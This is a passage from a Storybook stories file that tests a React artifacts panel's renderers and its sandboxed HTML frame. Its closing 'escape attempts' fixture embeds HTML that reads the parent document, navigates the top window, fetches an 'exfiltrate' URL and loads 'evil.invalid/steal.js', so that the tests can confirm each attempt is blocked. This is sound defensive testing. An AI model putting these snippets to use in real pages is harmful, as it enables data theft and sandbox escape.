import type { Meta, StoryObj } from "@storybook/react-vite";
import { expect, userEvent, waitFor, within } from "storybook/test";
import { useEffect, useRef, type ReactNode } from "react";
import { APIProvider } from "@/browser/contexts/API";
import { createMockORPCClient } from "@/browser/stories/mocks/orpc";
import { PIXEL_DISABLED } from "@/browser/stories/meta";
import type {
  ArtifactEntry,
  ArtifactListing,
  ArtifactReadResult,
} from "@/common/orpc/schemas/artifacts";
import { getArtifactKind } from "@/common/utils/artifactKind";
import { ArtifactsPanel } from "./ArtifactsPanel";
import { writeArtifactSelection } from "./artifactSelection";
import { ArtifactViewer } from "./ArtifactViewer";
import { openMcpAppViewTab } from "./mcpAppViewsStore";
import { AppViewTabPanel } from "../AppViewTab/AppViewTab";
import type { McpAppView } from "@/common/orpc/schemas/mcpApps";

/**
 * Desktop and browser mode differ only in what the frame may navigate to (the desktop app
 * blocks it). Storybook has no preload bridge, so stories stub it as the desktop app, and
 * restore the original on unmount; `parameters.browserMode` stories remove it.
 */
function WindowApiStub(props: { browserMode: boolean; children: ReactNode }) {
  const originalApiRef = useRef(window.api);
  if (props.browserMode) {
    delete window.api;
  } else {
    window.api = {
      platform: "linux",
      versions: {},
      getIsRosetta: () => Promise.resolve(false),
    };
  }
  useEffect(() => {
    const savedApi = originalApiRef.current;
    return () => {
      window.api = savedApi;
    };
  }, []);
  return <>{props.children}</>;
}

const meta: Meta<typeof ArtifactsPanel> = {
  title: "Features/RightSidebar/ArtifactsPanel",
  component: ArtifactsPanel,
  decorators: [
    (Story, context) => (
      <WindowApiStub browserMode={context.parameters.browserMode === true}>
        {/* The workspace shell a wide-window fullscreen panel pins over (pinOverWorkspace). It
            fills the canvas here: no left sidebar in these stories. */}
        <div data-workspace-shell="">
          <Story />
        </div>
      </WindowApiStub>
    ),
  ],
  parameters: {
    layout: "fullscreen",
    viewport: {
      options: {
        // Mirror Pixel's named `phone` and `laptop` viewports so the stories' globals pin the
        // same widths locally that CI snapshots.
        phone390: {
          name: "Phone 390",
          styles: { width: "390px", height: "844px" },
          type: "mobile",
        },
        laptop1200: {
          name: "Laptop 1200",
          styles: { width: "1200px", height: "900px" },
          type: "desktop",
        },
      },
    },
  },
};

export default meta;
type Story = StoryObj<typeof meta>;

const WORKSPACE_ID = "ws-story-artifacts";

// 480x300 bar chart PNG, generated for these stories.
const CHART_PNG_BASE64 =
  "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";

const MARKDOWN = [
  "# Weekly report",
  "",
  "Throughput rose **18%** after the queue change. The chart below is a relative image link,",
  "read from the artifact's folder.",
  "",
  "![Throughput by service](img/chart.png)",
  "",
  "| Service | p95 (ms) |",
  "| ------- | -------- |",
  "| api     | 142      |",
  "| worker  | 388      |",
  "",
  "- Queue depth is stable",
  "- Retries dropped to `0.4%`",
].join("\n");

const JSON_TABLE = JSON.stringify(
  {
    $xum: "table",
    columns: ["service", "requests", "p95_ms", "healthy"],
    rows: [
      { service: "api", requests: 182340, p95_ms: 142, healthy: true },
      { service: "worker", requests: 40211, p95_ms: 388, healthy: true },
      { service: "billing", requests: 9120, p95_ms: 912, healthy: false },
      { service: "search", requests: 66012, p95_ms: 205, healthy: true },
    ],
  },
  null,
  2
);

const CSV = [
  "region,quarter,revenue,note",
  'us-east,Q1,1204000,"Includes ""launch"" promo"',
  "us-west,Q1,980500,",
  'eu-central,Q1,1100230,"Multi-line',
  'note"',
  "ap-south,Q1,402100,Ragged row,extra",
].join("\r\n");

const HTML = `<!doctype html>
<html>
<head>
<style>
  body { font-family: system-ui, sans-serif; margin: 0; padding: 16px; background: #0f172a; color: #e2e8f0; }
  h1 { font-size: 18px; margin: 0 0 12px; }
  .bars { display: flex; gap: 8px; align-items: flex-end; height: 140px; }
  .bar { flex: 1; background: linear-gradient(#38bdf8, #6366f1); border-radius: 4px 4px 0 0; }
  p { font-size: 13px; color: #94a3b8; }
</style>
</head>
<body>
  <h1>Sandboxed HTML artifact</h1>
  <div class="bars">
    <div class="bar" style="height:40%"></div><div class="bar" style="height:75%"></div>
    <div class="bar" style="height:55%"></div><div class="bar" style="height:90%"></div>
  </div>
  <p id="theme"></p>
  <script>
    document.getElementById("theme").textContent = "Host theme: " + window.xum.theme;
  </script>
</body>
</html>`;

const DIFF = `diff --git a/src/queue.ts b/src/queue.ts
index 3b18e51..a9c2f04 100644
--- a/src/queue.ts
+++ b/src/queue.ts
@@ -10,6 +10,9 @@ export class Queue {
   private items: Job[] = [];
 
-  push(job: Job) {
-    this.items.push(job);
+  push(job: Job): void {
+    if (this.items.length >= this.limit) {
+      throw new Error("queue full");
+    }
+    this.items.push(job);
   }
 }
`;

function ok(
  path: string,
  content: string,
  encoding: "utf8" | "base64" = "utf8"
): ArtifactReadResult {
  return {
    status: "ok",
    path,
    kind: getArtifactKind(path),
    size: content.length,
    modifiedMs: 1,
    encoding,
    content,
    lossless: true,
  };
}

const FILES: Record<string, ArtifactReadResult> = {
  "report.md": ok("report.md", MARKDOWN),
  "img/chart.png": ok("img/chart.png", CHART_PNG_BASE64, "base64"),
  "services.json": ok("services.json", JSON_TABLE),
  "revenue.csv": ok("revenue.csv", CSV),
  "dashboard.html": ok("dashboard.html", HTML),
  "queue.diff": ok("queue.diff", DIFF),
};

function listingFor(files: Record<string, ArtifactReadResult>): ArtifactListing {
  const entries: ArtifactEntry[] = Object.values(files).map((file, index) => ({
    path: file.path,
    kind: file.kind,
    size: file.size,
    modifiedMs: 100 - index,
  }));
  return { available: true, dir: "/scratch/artifacts", entries, truncated: false };
}

function renderPanel(
  selectedPath: string,
  files: Record<string, ArtifactReadResult> = FILES,
  options: {
    allowCdn?: boolean;
    workspaceId?: string;
    sendInteractionError?: string;
    onSetState?: (input: { path: string; state: unknown }) => void;
  } = {}
) {
  const workspaceId = options.workspaceId ?? WORKSPACE_ID;
  writeArtifactSelection(workspaceId, { scope: "artifact", path: selectedPath });
  return (
    <APIProvider
      client={createMockORPCClient({
        artifacts: {
          listing: listingFor(files),
          files,
          sendInteractionError: options.sendInteractionError,
          onSetState: options.onSetState,
        },
        userPreferences: { ui: { artifactsAllowCdnScripts: options.allowCdn ?? true } },
      })}
    >
      {/* Sidebar-like column: fills a phone screen, right-docked at laptop width. */}
      <div className="bg-background flex h-screen justify-end">
        <div className="bg-sidebar border-border-light h-full w-full max-w-[440px] border-l">
          <ArtifactsPanel workspaceId={workspaceId} />
        </div>
      </div>
    </APIProvider>
  );
}

// Per-renderer stories are for local review and play tests. Pixel captures the two gallery
// stories below instead (4 snapshots, not 24): the Pixel budget has no headroom.
const PHONE = {
  globals: { viewport: { value: "phone390", isRotated: false } },
  parameters: { pixel: PIXEL_DISABLED },
} as const;
const LAPTOP = {
  globals: { viewport: { value: "laptop1200", isRotated: false } },
  parameters: { pixel: PIXEL_DISABLED },
} as const;

const waitForMarkdown = async (canvasElement: HTMLElement) => {
  const canvas = within(canvasElement);
  await canvas.findByRole("heading", { name: "Weekly report" });
  const image = await canvas.findByRole("img", { name: "Throughput by service" });
  await waitFor(() => expect(image.getAttribute("src")).toMatch(/^data:image\/png;base64,/));
};
const waitForJsonTable = async (canvasElement: HTMLElement) => {
  const canvas = within(canvasElement);
  await canvas.findByRole("columnheader", { name: "p95_ms" });
  await canvas.findByRole("cell", { name: "billing" });
};
const waitForCsv = async (canvasElement: HTMLElement) => {
  await within(canvasElement).findByRole("cell", { name: 'Includes "launch" promo' });
};
const waitForHtml = async (canvasElement: HTMLElement) => {
  const frame = await within(canvasElement).findByTestId("artifact-frame");
  await expect(frame.getAttribute("sandbox")).toBe("allow-scripts");
};
const zoomImage = async (canvasElement: HTMLElement) => {
  const canvas = within(canvasElement);
  const image = await canvas.findByRole("img", { name: "img/chart.png" });
  await waitFor(() => expect((image as HTMLImageElement).naturalWidth).toBe(480));
  await userEvent.click(canvas.getByRole("button", { name: "Actual size (100%)" }));
  await userEvent.click(canvas.getByRole("button", { name: "Zoom in" }));
  await canvas.findByText(/125%/);
};
const waitForDiff = async (canvasElement: HTMLElement) => {
  await within(canvasElement).findByText("src/queue.ts");
};

const RENDERERS = [
  { path: "report.md", ready: waitForMarkdown },
  { path: "services.json", ready: waitForJsonTable },
  { path: "revenue.csv", ready: waitForCsv },
  { path: "dashboard.html", ready: waitForHtml },
  { path: "img/chart.png", ready: zoomImage },
  { path: "queue.diff", ready: waitForDiff },
] as const;

export const MarkdownPhone: Story = {
  ...PHONE,
  render: () => renderPanel("report.md"),
  play: ({ canvasElement }) => waitForMarkdown(canvasElement),
};
export const MarkdownLaptop: Story = {
  ...LAPTOP,
  render: () => renderPanel("report.md"),
  play: ({ canvasElement }) => waitForMarkdown(canvasElement),
};
export const JsonTablePhone: Story = {
  ...PHONE,
  render: () => renderPanel("services.json"),
  play: ({ canvasElement }) => waitForJsonTable(canvasElement),
};
export const JsonTableLaptop: Story = {
  ...LAPTOP,
  render: () => renderPanel("services.json"),
  play: ({ canvasElement }) => waitForJsonTable(canvasElement),
};
export const CsvPhone: Story = {
  ...PHONE,
  render: () => renderPanel("revenue.csv"),
  play: ({ canvasElement }) => waitForCsv(canvasElement),
};
export const CsvLaptop: Story = {
  ...LAPTOP,
  render: () => renderPanel("revenue.csv"),
  play: ({ canvasElement }) => waitForCsv(canvasElement),
};
export const HtmlSandboxPhone: Story = {
  ...PHONE,
  render: () => renderPanel("dashboard.html"),
  play: ({ canvasElement }) => waitForHtml(canvasElement),
};
/** Outside the desktop app (phones) the artifact previews with its bridge and frame Annotate. */
export const HtmlBrowserMode: Story = {
  parameters: { pixel: PIXEL_DISABLED, browserMode: true },
  render: () => renderPanel("dashboard.html"),
  play: async ({ canvasElement }) => {
    await waitForHtml(canvasElement);
    await within(canvasElement).findByRole("button", { name: "Annotate" });
  },
};
export const HtmlSandboxLaptop: Story = {
  ...LAPTOP,
  render: () => renderPanel("dashboard.html"),
  play: ({ canvasElement }) => waitForHtml(canvasElement),
};
export const ImageZoomPhone: Story = {
  ...PHONE,
  render: () => renderPanel("img/chart.png"),
  play: ({ canvasElement }) => zoomImage(canvasElement),
};
export const ImageZoomLaptop: Story = {
  ...LAPTOP,
  render: () => renderPanel("img/chart.png"),
  play: ({ canvasElement }) => zoomImage(canvasElement),
};
export const DiffPhone: Story = {
  ...PHONE,
  render: () => renderPanel("queue.diff"),
  play: ({ canvasElement }) => waitForDiff(canvasElement),
};
export const DiffLaptop: Story = {
  ...LAPTOP,
  render: () => renderPanel("queue.diff"),
  play: ({ canvasElement }) => waitForDiff(canvasElement),
};

/** Every renderer at once, one panel per cell: stacked on phones, a 3-column grid on laptops. */
function renderGallery() {
  for (const renderer of RENDERERS) {
    writeArtifactSelection(`${WORKSPACE_ID}-${renderer.path}`, {
      scope: "artifact",
      path: renderer.path,
    });
  }
  return (
    <APIProvider
      client={createMockORPCClient({ artifacts: { listing: listingFor(FILES), files: FILES } })}
    >
      <div className="bg-background grid grid-cols-1 gap-2 p-2 min-[1000px]:grid-cols-3">
        {RENDERERS.map((renderer) => (
          <div
            key={renderer.path}
            data-gallery-cell={renderer.path}
            className="bg-sidebar border-border-light h-[420px] min-w-0 border"
          >
            <ArtifactsPanel workspaceId={`${WORKSPACE_ID}-${renderer.path}`} />
          </div>
        ))}
      </div>
    </APIProvider>
  );
}

async function waitForGallery(canvasElement: HTMLElement) {
  for (const renderer of RENDERERS) {
    const cell = canvasElement.querySelector<HTMLElement>(`[data-gallery-cell="${renderer.path}"]`);
    await expect(cell).not.toBeNull();
    await renderer.ready(cell!);
  }
}

export const GalleryPhone: Story = {
  globals: { viewport: { value: "phone390", isRotated: false } },
  parameters: { pixel: { matrix: { themes: ["dark", "light"], viewports: ["phone"] } } },
  render: renderGallery,
  play: ({ canvasElement }) => waitForGallery(canvasElement),
};

export const GalleryLaptop: Story = {
  globals: { viewport: { value: "laptop1200", isRotated: false } },
  parameters: { pixel: { matrix: { themes: ["dark", "light"], viewports: ["laptop"] } } },
  render: renderGallery,
  play: ({ canvasElement }) => waitForGallery(canvasElement),
};

const CANVAS = JSON.stringify(
  {
    $xum: "canvas",
    blocks: [
      {
        type: "markdown",
        text: "# Q3 service review\n\nLatency held steady while traffic grew. Numbers below come from `data/throughput.json`.",
      },
      { type: "stat", label: "Requests", value: "297k", delta: "+18% vs Q2" },
      { type: "stat", label: "p95 latency", value: "142 ms", delta: "-6 ms" },
      { type: "stat", label: "Error rate", value: "0.4%" },
      {
        type: "chart",
        kind: "bar",
        title: "Requests by service (inline data)",
        data: [
          { service: "api", requests: 182340 },
          { service: "worker", requests: 40211 },
          { service: "search", requests: 66012 },
          { service: "billing", requests: 9120 },
        ],
        x: "service",
        y: "requests",
      },
      {
        type: "chart",
        kind: "line",
        title: "Weekly throughput (data/throughput.json)",
        data: "data/throughput.json#/series",
        x: "week",
        y: ["api", "worker"],
      },
      {
        type: "table",
        columns: ["service", "owner", "status"],
        rows: [
          { service: "api", owner: "platform", status: "healthy" },
          { service: "billing", owner: "payments", status: "degraded after the 2026-09-14 deploy" },
          ["search", "discovery", "healthy"],
        ],
      },
      { type: "diff", patch: DIFF },
      { type: "image", src: "img/chart.png", alt: "Throughput chart" },
      {
        type: "button",
        label: "Draft the Q4 plan",
        send: "Draft a Q4 plan from this review.",
        data: { quarter: "Q3" },
      },
      { type: "widget", note: "a type this renderer does not know" },
    ],
  },
  null,
  2
);

const CANVAS_FILES: Record<string, ArtifactReadResult> = {
  "q3.canvas.json": ok("q3.canvas.json", CANVAS),
  "data/throughput.json": ok(
    "data/throughput.json",
    JSON.stringify({
      series: [
        { week: "W1", api: 12.1, worker: 3.2 },
        { week: "W2", api: 13.4, worker: 3.1 },
        { week: "W3", api: 12.8, worker: 3.9 },
        { week: "W4", api: 15.2, worker: 4.4 },
        { week: "W5", api: 16.0, worker: 4.1 },
      ],
    })
  ),
  "img/chart.png": FILES["img/chart.png"],
};

/**
 * Every canvas block type, rendered by the viewer directly so the button has interactions
 * (the panel wires those itself). One story, phone + laptop: the column is the sidebar width.
 */
export const CanvasGallery: Story = {
  parameters: {
    pixel: { matrix: { themes: ["dark", "light"], viewports: ["phone", "laptop"] } },
  },
  render: () => (
    <APIProvider
      client={createMockORPCClient({
        artifacts: { listing: listingFor(CANVAS_FILES), files: CANVAS_FILES },
      })}
    >
      <div className="bg-background flex justify-end">
        <div className="bg-sidebar border-border-light w-full max-w-[440px] min-w-0 border-l">
          <ArtifactViewer
            result={CANVAS_FILES["q3.canvas.json"]}
            workspaceId={WORKSPACE_ID}
            interactions={{ requestSend: () => undefined }}
          />
        </div>
      </div>
    </APIProvider>
  ),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await canvas.findByRole("heading", { name: "Q3 service review" });
    await canvas.findByText("Unsupported block: widget");
    await canvas.findByRole("button", { name: "Draft the Q4 plan" });
    const image = await canvas.findByRole("img", { name: "Throughput chart" });
    await waitFor(() => expect(image.getAttribute("src")).toMatch(/^data:image\/png;base64,/));
    // Both charts drew (the second from the referenced file, via its JSON pointer).
    await waitFor(() => expect(canvasElement.querySelectorAll(".recharts-wrapper").length).toBe(2));
  },
};

const INTERACTIVE_CANVAS = JSON.stringify({
  $xum: "canvas",
  blocks: [
    {
      type: "markdown",
      text: "# Rollout options\n\nPlan B ships the cache behind a flag and keeps the old path for a week.",
    },
    { type: "stat", label: "Risk", value: "Low", delta: "-2 vs plan A" },
    { type: "button", label: "Approve plan B", send: "Approve plan B.", data: { plan: "B" } },
  ],
});

/**
 * Host-owned controls around an artifact (M5b): the confirm strip with its error after a clicked
 * canvas send failed (a clicked send that works shows no strip), and annotate mode with a text
 * selection's comment box open.
 */
export const SendStripAndAnnotate: Story = {
  parameters: {
    pixel: { matrix: { themes: ["dark", "light"], viewports: ["phone", "laptop"] } },
  },
  render: () =>
    renderPanel(
      "rollout.canvas.json",
      { "rollout.canvas.json": ok("rollout.canvas.json", INTERACTIVE_CANVAS) },
      { sendInteractionError: "Workspace not found: story" }
    ),
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await userEvent.click(await canvas.findByRole("button", { name: "Approve plan B" }));
    const strip = await canvas.findByTestId("artifact-send-strip");
    await within(strip).findByText("Approve plan B.");
    await within(strip).findByText("Workspace not found: story");
    // Send arms shortly after the strip appears; wait so the snapshot is stable.
    const send = within(strip).getByRole("button", { name: "Send" });
    await waitFor(() => expect(send).toBeEnabled(), { timeout: 5000 });

    await userEvent.click(canvas.getByRole("button", { name: "Annotate" }));
    await canvas.findByText("Annotating: select text to comment on it.");
    const paragraph = await canvas.findByText(/Plan B ships the cache/);
    const text = paragraph.firstChild!;
    const range = canvasElement.ownerDocument.createRange();
    range.setStart(text, 0);
    range.setEnd(text, "Plan B ships the cache".length);
    const selection = canvasElement.ownerDocument.getSelection()!;
    selection.removeAllRanges();
    selection.addRange(range);
    paragraph.dispatchEvent(new MouseEvent("mouseup", { bubbles: true }));
    const popover = await canvas.findByTestId("artifact-annotation-popover");
    await within(popover).findByText("“Plan B ships the cache”");
  },
};

function renderPinMenu() {
  const workspaceId = `${WORKSPACE_ID}-pin-menu`;
  writeArtifactSelection(workspaceId, { scope: "artifact", path: "report.md" });
  return (
    <APIProvider
      client={createMockORPCClient({ artifacts: { listing: listingFor(FILES), files: FILES } })}
    >
      <div className="bg-background flex h-screen justify-end">
        <div className="bg-sidebar border-border-light h-full w-full max-w-[440px] border-l">
          <ArtifactsPanel workspaceId={workspaceId} />
        </div>
      </div>
    </APIProvider>
  );
}

export const PinMenuOpen: Story = {
  parameters: { pixel: { matrix: { themes: ["dark", "light"], viewports: ["laptop"] } } },
  render: renderPinMenu,
  play: async ({ canvasElement }) => {
    await waitForMarkdown(canvasElement);
    const canvas = within(canvasElement);
    await userEvent.click(await canvas.findByRole("button", { name: "Pin to shelf" }));
    const menu = await canvas.findByRole("menu", { name: "Pin to shelf" });
    await within(menu).findByRole("menuitem", { name: "Pin to global shelf" });
  },
};

/** Picker open on the Shelf group (M5c): project then global entries, with who pinned them. */
function renderShelfPicker() {
  const workspaceId = `${WORKSPACE_ID}-shelf`;
  writeArtifactSelection(workspaceId, { scope: "artifact", path: "report.md" });
  const now = Date.now();
  const entry = (
    scope: "project" | "global",
    file: string,
    title: string,
    pinnedBy: "agent" | "user",
    minutesAgo: number
  ) => ({
    scope,
    name: file,
    file,
    title,
    kind: getArtifactKind(file),
    size: 2048,
    sourceWorkspaceId: "ws-other",
    sourcePath: file,
    pinnedAtMs: now - minutesAgo * 60_000,
    pinnedBy,
  });
  return (
    <APIProvider
      client={createMockORPCClient({
        artifacts: {
          listing: listingFor(FILES),
          files: FILES,
          shelf: {
            project: {
              available: true,
              entries: [
                entry("project", "migration-plan.md", "migration plan", "agent", 12),
                entry("project", "schema.svg", "schema diagram", "user", 300),
              ],
            },
            global: [entry("global", "style-guide.html", "style guide", "user", 60 * 30)],
          },
        },
      })}
    >
      <div className="bg-background flex h-screen justify-end">
        <div className="bg-sidebar border-border-light h-full w-full max-w-[440px] border-l">
          <ArtifactsPanel workspaceId={workspaceId} />
        </div>
      </div>
    </APIProvider>
  );
}

const openShelfPicker = async (canvasElement: HTMLElement) => {
  await waitForMarkdown(canvasElement);
  await userEvent.click(within(canvasElement).getByRole("combobox", { name: "Artifact" }));
  // Radix portals the list to document.body.
  const listbox = await within(document.body).findByRole("listbox");
  await within(listbox).findByText("Shelf");
  await within(listbox).findByText("project · pinned by agent");
  await within(listbox).findByText("global · pinned by you");
};

export const ShelfPickerPhone: Story = {
  parameters: { pixel: { matrix: { themes: ["dark", "light"], viewports: ["phone"] } } },
  globals: { viewport: { value: "phone390", isRotated: false } },
  render: renderShelfPicker,
  play: ({ canvasElement }) => openShelfPicker(canvasElement),
};

export const ShelfPickerLaptop: Story = {
  parameters: { pixel: { matrix: { themes: ["dark", "light"], viewports: ["laptop"] } } },
  render: renderShelfPicker,
  play: ({ canvasElement }) => openShelfPicker(canvasElement),
};

/**
 * Picker with one published report and 12 screenshots the agent kept next to it (only the
 * report was published). The screenshots are newer, yet the report leads and they wait
 * under a collapsed "Other files" group.
 */
function renderOtherFilesPicker() {
  const workspaceId = `${WORKSPACE_ID}-other-files`;
  // No stored selection, so the story also shows the default pick.
  writeArtifactSelection(workspaceId, { scope: "artifact", path: null });
  const files: Record<string, ArtifactReadResult> = {};
  for (let n = 1; n <= 11; n++) {
    const path = `img/step-${String(n).padStart(2, "0")}.png`;
    files[path] = ok(path, CHART_PNG_BASE64, "base64");
  }
  files["img/chart.png"] = FILES["img/chart.png"];
  files["report.md"] = FILES["report.md"];
  const listing = listingFor(files);
  if (listing.available) listing.publishedPaths = ["report.md"];
  return (
    <APIProvider
      client={createMockORPCClient({
        artifacts: { listing, files },
      })}
    >
      <div className="bg-background flex h-screen justify-end">
        <div className="bg-sidebar border-border-light h-full w-full max-w-[440px] border-l">
          <ArtifactsPanel workspaceId={workspaceId} />
        </div>
      </div>
    </APIProvider>
  );
}

const toggleOtherFiles = async (canvasElement: HTMLElement) => {
  await waitForMarkdown(canvasElement);
  // Looked up before opening: the open list hides the rest of the page from role queries.
  const trigger = within(canvasElement).getByRole("combobox", { name: "Artifact" });
  await userEvent.click(trigger);
  // Radix portals the list to document.body.
  const listbox = await within(document.body).findByRole("listbox");
  await within(listbox).findByText("Other files");
  const show = await within(listbox).findByRole("option", { name: "Show 12 other files" });
  await expect(within(listbox).queryByRole("option", { name: "img/step-01.png" })).toBeNull();

  // Keyboard: the list opens on the selected report; the toggle is the next item.
  await userEvent.keyboard("{ArrowDown}");
  await waitFor(() => expect(document.activeElement).toBe(show));
  await userEvent.keyboard("{Enter}");
  await within(listbox).findByRole("option", { name: "img/step-01.png" });
  await expect(within(document.body).getByRole("listbox")).toBe(listbox);

  // Pointer: collapsing keeps the list open too, and the selection stays on the report.
  await userEvent.click(within(listbox).getByRole("option", { name: "Hide other files" }));
  await within(listbox).findByRole("option", { name: "Show 12 other files" });
  await expect(within(listbox).queryByRole("option", { name: "img/step-01.png" })).toBeNull();
  await expect(within(document.body).getByRole("listbox")).toBe(listbox);
  await expect(trigger.textContent).toContain("report.md");
};

export const OtherFilesPickerPhone: Story = {
  parameters: { pixel: { matrix: { themes: ["dark", "light"], viewports: ["phone"] } } },
  globals: { viewport: { value: "phone390", isRotated: false } },
  render: renderOtherFilesPicker,
  play: ({ canvasElement }) => toggleOtherFiles(canvasElement),
};

export const OtherFilesPickerLaptop: Story = {
  parameters: { pixel: { matrix: { themes: ["dark", "light"], viewports: ["laptop"] } } },
  render: renderOtherFilesPicker,
  play: ({ canvasElement }) => toggleOtherFiles(canvasElement),
};

// ---------------------------------------------------------------------------------------------
// Escape attempts (executed in a real browser by the Storybook test runner).
//
// The artifact tries to reach the app and reports what happened with a plain postMessage that
// this story listens for directly (not through the bridge, which would drop it). CSP
// violations are recorded from inside the frame, so the CDN assertions do not depend on
// network access: with CDN scripts off, the jsDelivr Chart.js tag must raise a script-src
// violation; with them on, it must not (it then loads, or fails only on the network).
// ---------------------------------------------------------------------------------------------

const ESCAPE_HTML = `<!doctype html>
<html><head>
<script>
  var results = { violations: [] };
  document.addEventListener("securitypolicyviolation", function (e) {
    results.violations.push({ directive: e.effectiveDirective, blocked: String(e.blockedURI) });
  });
  function attempt(fn) { try { fn(); return "allowed"; } catch (e) { return "blocked:" + e.name; } }
  results.parentDocument = attempt(function () { return parent.document.body.innerHTML.length; });
  results.localStorage = attempt(function () { return window.localStorage.getItem("x"); });
  results.topNavigation = attempt(function () { top.location.href = "https://example.com/escaped"; });
  var fetched = fetch("https://example.com/exfiltrate").then(
    function () { return "allowed"; },
    function (e) { return "blocked:" + e.name; }
  );
  window.addEventListener("load", function () {
    fetched.then(function (fetchResult) {
      setTimeout(function () {
        results.fetch = fetchResult;
        results.chartLoaded = typeof window.Chart === "function";
        parent.postMessage({ xumEscapeTest: results }, "*");
      }, 300);
    });
  });
</script>
<script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.1/dist/chart.umd.min.js"></script>
<script src="https://evil.invalid/steal.js"></script>
</head><body><p>escape test</p></body></html>`;

interface EscapeResults {
  violations: Array<{ directive: string; blocked: string }>;
  parentDocument: string;
  localStorage: string;
  topNavigation: string;
  fetch: string;
  chartLoaded: boolean;
}

let escapeResults: EscapeResults | null = null;
const collectEscapeResults = () => {
  escapeResults = null;
  const handler = (event: MessageEvent) => {
    const data = event.data as { xumEscapeTest?: EscapeResults } | null;
    if (data?.xumEscapeTest != null) escapeResults = data.xumEscapeTest;
  };
  window.addEventListener("message", handler);
  return () => window.removeEventListener("message", handler);
};

async function assertEscapeAttemptsFail(allowCdn: boolean) {
  const startUrl = window.location.href;
  await waitFor(() => expect(escapeResults).not.toBeNull(), { timeout: 15000 });
  const results = escapeResults!;
  await expect(results.parentDocument).toMatch(/^blocked/);
  await expect(results.localStorage).toMatch(/^blocked/);
  await expect(results.fetch).toMatch(/^blocked/);
  // Top navigation is refused (Chromium throws; either way the story page must not move).
  await expect(results.topNavigation).not.toBe("allowed");
  await expect(window.location.href).toBe(startUrl);
  const blockedHost = (host: string) => results.violations.some((v) => v.blocked.includes(host));
  await expect(blockedHost("evil.invalid")).toBe(true);
  await expect(blockedHost("example.com")).toBe(true);
